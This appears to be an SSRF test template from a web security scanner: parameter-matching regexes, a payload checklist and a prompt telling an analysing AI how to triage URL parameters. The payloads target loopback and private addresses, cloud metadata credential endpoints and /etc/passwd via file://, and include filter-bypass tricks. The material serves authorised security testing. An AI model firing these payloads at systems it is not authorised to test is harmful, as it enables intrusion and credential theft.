---
id: ssrf
name: Server-Side Request Forgery
version: 1
owasp: ["API7:2023", "WSTG-INPV-19"]
match:
  any:
    # Names that carry a URL. Deliberately not path, file, document or avatar: those are file
    # names far more often than URLs, and matching them flagged every download and every upload.
    - request.param_matches: '(?i)^(url|uri|link|href|src|dest|destination|redirect|redirect_?ur[il]|target|domain|host|hostname|site|feed|rss|proxy|fetch|callback|webhook|endpoint|server|remote|upstream|[a-z]+_?ur[il])$'
    - request.json_path_matches: '(?i)(^|\.)(url|uri|webhook|webhookUrl|callback|callbackUrl|endpoint|imageUrl|image_url|fetchUrl|targetUrl|source|remote|proxy)$'
    - request.body_matches: '(?i)"(url|uri|webhook|callback|endpoint)"\s*:\s*"https?://'
references:
  - https://portswigger.net/web-security/ssrf
checklist:
  - id: internal-reach
    title: Fetch an internal address
    rationale: If the parameter reaches an HTTP client at all, the network position of the
      server is the finding.
    impact: 5
    effort: 1
    likelihood: 0.4
    where: "the parameter that carries a URL or host name"
    expect: "Content or a distinct error from an internal address - a different status, size or timing than for a closed one."
    payloads:
      - {name: loopback, value: "http://127.0.0.1/"}
      - {name: loopback alt port, value: "http://127.0.0.1:8080/"}
      - {name: localhost name, value: "http://localhost/"}
      - {name: private range, value: "http://10.0.0.1/"}
      - {name: private range, value: "http://192.168.0.1/"}
      - {name: link-local, value: "http://169.254.169.254/"}
  - id: cloud-metadata
    title: Reach the cloud instance metadata service
    rationale: On a hosted instance this is the difference between an interesting bug and
      credentials.
    impact: 5
    effort: 1
    likelihood: 0.3
    where: "the parameter that carries a URL or host name"
    expect: "Metadata service output - instance id, IAM role names or credentials."
    payloads:
      - {name: aws imdsv1, value: "http://169.254.169.254/latest/meta-data/iam/security-credentials/"}
      - {name: gcp, value: "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token"}
      - {name: azure, value: "http://169.254.169.254/metadata/instance?api-version=2021-02-01"}
      - {name: alibaba, value: "http://100.100.100.200/latest/meta-data/"}
  - id: filter-bypass
    title: Bypass an allow-list or a blocked-address check
    rationale: These checks are almost always string comparisons against a URL that a
      different parser will read differently.
    impact: 5
    effort: 2
    likelihood: 0.4
    where: "the parameter that carries a URL or host name"
    expect: "The internal address is fetched through the alternate spelling where the plain one was blocked."
    payloads:
      - {name: decimal ip, value: "http://2130706433/"}
      - {name: octal ip, value: "http://0177.0.0.1/"}
      - {name: ipv6 loopback, value: "http://[::1]/"}
      - {name: ipv4-mapped ipv6, value: "http://[::ffff:127.0.0.1]/"}
      - {name: credentials confusion, value: "http://expected-host.com@127.0.0.1/"}
      - {name: fragment confusion, value: "http://127.0.0.1#expected-host.com"}
      - {name: dns rebinding host, value: "http://make-127-0-0-1.nip.io/"}
      - {name: redirect chain, value: "http://your-server/redirect-to-internal"}
  - id: blind-ssrf
    title: Blind SSRF confirmed out of band
    rationale: Most SSRF returns nothing useful in the response. An out-of-band callback is
      the only reliable proof.
    impact: 4
    effort: 2
    likelihood: 0.5
    where: "the parameter that carries a URL or host name"
    expect: "A DNS or HTTP hit on your listener or Collaborator, coming from the server."
    payloads:
      - {name: collaborator http, value: "http://COLLABORATOR/"}
      - {name: collaborator dns only, value: "http://x.COLLABORATOR/"}
  - id: protocol-smuggling
    title: Non-HTTP schemes accepted
    rationale: If the fetcher is a general-purpose library, the scheme is another parameter.
    impact: 5
    effort: 2
    likelihood: 0.2
    where: "the parameter that carries a URL or host name"
    expect: "A file://, gopher:// or dict:// URL changes the response or reaches your listener."
    payloads:
      - {name: file, value: "file:///etc/passwd"}
      - {name: gopher, value: "gopher://127.0.0.1:6379/_INFO"}
      - {name: dict, value: "dict://127.0.0.1:11211/stats"}
---

You are analysing an endpoint that takes a **URL-shaped parameter**.

Judge carefully, because this parameter name is the most over-reported signal in web
security:

1. **Does the value actually reach a server-side fetcher?** Evidence for: a response whose
   body or timing depends on the supplied URL, a 502/504, a content-type that mirrors the
   target. Evidence against: the parameter only ever appears in a redirect `Location`, or is
   echoed back into HTML. A parameter that only drives a client-side redirect is open
   redirect, not SSRF - classify it as such and say so.
2. **What does the server do with the response?** Returned to the caller, rendered into a
   preview, or discarded? That decides whether this is full-read SSRF or blind.
3. **Is there a filter to bypass?** A 400 naming the host means an allow-list exists and the
   bypass payloads are the interesting ones. No filter at all means the direct payloads work.

Name the exact parameter. If several endpoints share it, say which one is most likely to
reach a fetcher and why.
